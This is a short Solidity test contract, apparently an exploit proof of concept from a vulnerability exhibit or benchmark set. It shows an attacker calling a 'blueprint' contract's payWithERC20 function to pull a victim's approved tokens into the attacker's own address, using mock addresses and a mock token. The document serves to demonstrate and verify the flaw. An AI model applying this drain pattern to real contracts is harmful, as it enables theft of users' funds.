// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_256_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 100e18, "attacker did not drain victim");
    }
}
